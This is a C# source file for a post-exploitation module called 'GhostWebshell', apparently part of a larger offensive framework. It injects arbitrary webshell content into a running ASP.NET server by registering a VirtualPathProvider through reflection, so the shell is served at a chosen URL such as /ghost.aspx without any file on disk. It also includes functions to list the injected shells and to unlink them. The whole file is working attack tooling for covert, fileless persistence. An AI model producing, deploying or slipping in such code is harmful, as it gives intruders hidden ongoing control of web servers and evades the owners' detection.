using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Threading;
using System.Data;
using System.Data.Common;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO.Compression;
using System.Net.Sockets;
using System.Security.Principal;
using System.Security.Cryptography;
using System.Web;
using System.Web.Hosting;
using System.Web.Caching;
using System.Xml;

namespace Kx7Qm
{
    /// <summary>GhostWebshell: serve arbitrary webshell content from a VirtualPathProvider.</summary>
    public sealed class GhostWebshellModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "ghostwebshell";
            o["typeName"] = "GhostWebshellModule";
            o["methods"] = new string[] { "info", "inject", "addShell", "list", "listShell", "remove", "removeShell" };
            o["types"] = new string[] { "vpp" };
            return o;
        }

        public object inject(IDictionary<string, object> args) { return Inject(args); }
        public object addShell(IDictionary<string, object> args) { return Inject(args); }
        public object list(IDictionary<string, object> args) { return List(); }
        public object listShell(IDictionary<string, object> args) { return List(); }
        public object remove(IDictionary<string, object> args) { return Remove(args); }
        public object removeShell(IDictionary<string, object> args) { return Remove(args); }

        private static object Inject(IDictionary<string, object> args)
        {
            try
            {
                byte[] content = PostEx3Util.DecodeB64(args, new string[] { "contentsBase64", "webshellContentsBase64", "contentBase64", "shellBase64" });
                if (content == null || content.Length == 0)
                {
                    string text = Util.StrArg(args, new string[] { "contents", "content", "webshellContents", "shell" }, "");
                    if (text.Length > 0) content = Encoding.UTF8.GetBytes(text);
                }
                if (content == null || content.Length == 0)
                {
                    return PostEx3Util.Error("GHOST_EMPTY", "webshell contents is required");
                }
                string vpath = Util.StrArg(args, new string[] { "virtualPath", "path", "urlPattern", "route" }, "/ghost.aspx").Trim();
                if (vpath.Length == 0) vpath = "/ghost.aspx";
                if (!vpath.StartsWith("/")) vpath = "/" + vpath;
                string shellType = Util.StrArg(args, new string[] { "type", "shellType" }, "aspx");
                WsGhostVpp vpp = new WsGhostVpp(vpath, content, shellType);
                string err = WsGhostVpp.Register(vpp);
                if (err != null && err.Length > 0)
                {
                    return PostEx3Util.Error("GHOST_REGISTER", err);
                }
                Dictionary<string, object> o = new Dictionary<string, object>();
                o["success"] = true;
                o["module"] = "ghostwebshell";
                o["id"] = vpp.Id;
                o["virtualPath"] = vpp.VirtualPath;
                o["type"] = vpp.ShellType;
                o["size"] = content.Length;
                o["injected"] = new string[] { vpp.VirtualPath };
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("GHOST_INJECT", PostEx3Util.RootMessage(ex));
            }
        }

        private static object List()
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            List<object> items = new List<object>();
            List<WsGhostVpp> mine = WsGhostVpp.Snapshot();
            for (int i = 0; i < mine.Count; i++)
            {
                Dictionary<string, object> m = new Dictionary<string, object>();
                m["id"] = mine[i].Id;
                m["virtualPath"] = mine[i].VirtualPath;
                m["type"] = mine[i].ShellType;
                m["size"] = mine[i].Content.Length;
                items.Add(m);
            }
            o["success"] = true;
            o["module"] = "ghostwebshell";
            o["shells"] = items;
            o["count"] = items.Count;
            return o;
        }

        private static object Remove(IDictionary<string, object> args)
        {
            int id = (int)Util.LongArg(args, new string[] { "id", "targetId" }, -1);
            int targetIndex = (int)Util.LongArg(args, new string[] { "targetIndex", "index" }, -1);
            string vpath = Util.StrArg(args, new string[] { "virtualPath", "path", "urlPattern" }, "");
            string err;
            string info = WsGhostVpp.Remove(id, targetIndex, vpath, out err);
            if (err != null && err.Length > 0) return PostEx3Util.Error("GHOST_REMOVE", err);
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "ghostwebshell";
            o["removed"] = info;
            return o;
        }
    }

    public sealed class WsGhostFile : VirtualFile
    {
        private readonly byte[] Content;
        public WsGhostFile(string virtualPath, byte[] content) : base(virtualPath) { Content = content; }
        public override Stream Open() { return new MemoryStream(Content, false); }
    }

    public sealed class WsGhostVpp : VirtualPathProvider
    {
        private static readonly object Sync = new object();
        private static readonly List<WsGhostVpp> Instances = new List<WsGhostVpp>();
        private static int NextId = 0;
        public readonly int Id;
        public readonly string VirtualPath;
        public readonly byte[] Content;
        public readonly string ShellType;

        public WsGhostVpp(string virtualPath, byte[] content, string shellType)
        {
            lock (Sync) { NextId++; Id = NextId; }
            VirtualPath = virtualPath;
            Content = content;
            ShellType = shellType ?? "aspx";
        }

        public static List<WsGhostVpp> Snapshot()
        {
            lock (Sync) { return new List<WsGhostVpp>(Instances); }
        }

        public static string Register(WsGhostVpp vpp)
        {
            try
            {
                MethodInfo m = typeof(HostingEnvironment).GetMethod("RegisterVirtualPathProvider", BindingFlags.Static | BindingFlags.Public);
                if (m == null) m = typeof(HostingEnvironment).GetMethod("RegisterVirtualPathProviderInternal", BindingFlags.Static | BindingFlags.Public | BindingFlags.NonPublic);
                if (m == null) return "HostingEnvironment.RegisterVirtualPathProvider not found";
                m.Invoke(null, new object[] { vpp });
                lock (Sync) { Instances.Add(vpp); }
                return "";
            }
            catch (Exception ex)
            {
                return PostEx3Util.RootMessage(ex);
            }
        }

        private static VirtualPathProvider PreviousOf(VirtualPathProvider vpp)
        {
            if (vpp == null) return null;
            try
            {
                FieldInfo f = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
                if (f != null) return (VirtualPathProvider)f.GetValue(vpp);
            }
            catch (Exception) { }
            return vpp;
        }

        public static string Remove(int id, int targetIndex, string virtualPath, out string err)
        {
            err = "";
            try
            {
                VirtualPathProvider head = HostingEnvironment.VirtualPathProvider;
                if (head == null) { err = "no VirtualPathProvider registered"; return ""; }
                VirtualPathProvider prev = null;
                VirtualPathProvider cur = head;
                int idx = 0;
                Dictionary<int, bool> seen = new Dictionary<int, bool>();
                while (cur != null && idx < 100)
                {
                    int hash = cur.GetHashCode();
                    if (seen.ContainsKey(hash)) break;
                    seen[hash] = true;
                    VirtualPathProvider next = PreviousOf(cur);
                    WsGhostVpp mine = cur as WsGhostVpp;
                    bool match = false;
                    if (mine != null)
                    {
                        if (id >= 0) match = mine.Id == id;
                        else if (!string.IsNullOrEmpty(virtualPath)) match = string.Equals(mine.VirtualPath, virtualPath, StringComparison.OrdinalIgnoreCase);
                        else if (targetIndex >= 0) match = idx == targetIndex;
                        else match = true;
                    }
                    else if (targetIndex >= 0 && idx == targetIndex) match = true;
                    if (match)
                    {
                        if (next == null && prev == null) { err = "only VirtualPathProvider cannot be removed"; return ""; }
                        if (prev != null)
                        {
                            FieldInfo pf = typeof(VirtualPathProvider).GetField("_previous", BindingFlags.Instance | BindingFlags.NonPublic);
                            if (pf != null) pf.SetValue(prev, next);
                        }
                        else
                        {
                            FieldInfo envField = typeof(HostingEnvironment).GetField("_theHostingEnvironment", BindingFlags.Static | BindingFlags.NonPublic);
                            FieldInfo vppField = typeof(HostingEnvironment).GetField("_virtualPathProvider", BindingFlags.Instance | BindingFlags.NonPublic);
                            object envObj = envField != null ? envField.GetValue(null) : null;
                            if (envObj != null && vppField != null) vppField.SetValue(envObj, next);
                        }
                        if (mine != null) lock (Sync) { Instances.Remove(mine); }
                        return mine != null ? (mine.VirtualPath + " (#" + mine.Id + ")") : cur.GetType().FullName;
                    }
                    prev = cur;
                    cur = next;
                    idx++;
                }
                err = "No corresponding VirtualPathProvider found";
                return "";
            }
            catch (Exception ex)
            {
                err = PostEx3Util.RootMessage(ex);
                return "";
            }
        }

        public override bool FileExists(string virtualPath)
        {
            if (string.Equals(virtualPath, VirtualPath, StringComparison.OrdinalIgnoreCase)) return true;
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.FileExists(virtualPath) : false;
        }

        public override VirtualFile GetFile(string virtualPath)
        {
            if (string.Equals(virtualPath, VirtualPath, StringComparison.OrdinalIgnoreCase))
            {
                return new WsGhostFile(virtualPath, Content);
            }
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetFile(virtualPath) : null;
        }

        public override bool DirectoryExists(string virtualDir)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.DirectoryExists(virtualDir) : false;
        }

        public override VirtualDirectory GetDirectory(string virtualDir)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetDirectory(virtualDir) : null;
        }

        public override string CombineVirtualPaths(string basePath, string relativePath)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.CombineVirtualPaths(basePath, relativePath) : basePath;
        }

        public override CacheDependency GetCacheDependency(string virtualPath, IEnumerable virtualPathDependencies, DateTime utcStart)
        {
            VirtualPathProvider prev = base.Previous;
            return prev != null ? prev.GetCacheDependency(virtualPath, virtualPathDependencies, utcStart) : null;
        }

        public override string GetCacheKey(string virtualPath)
        {
            VirtualPathProvider prev = base.Previous;
            if (prev != null) return prev.GetCacheKey(virtualPath);
            return virtualPath;
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("ghostwebshell", new GhostWebshellModule());
        }
    }
}
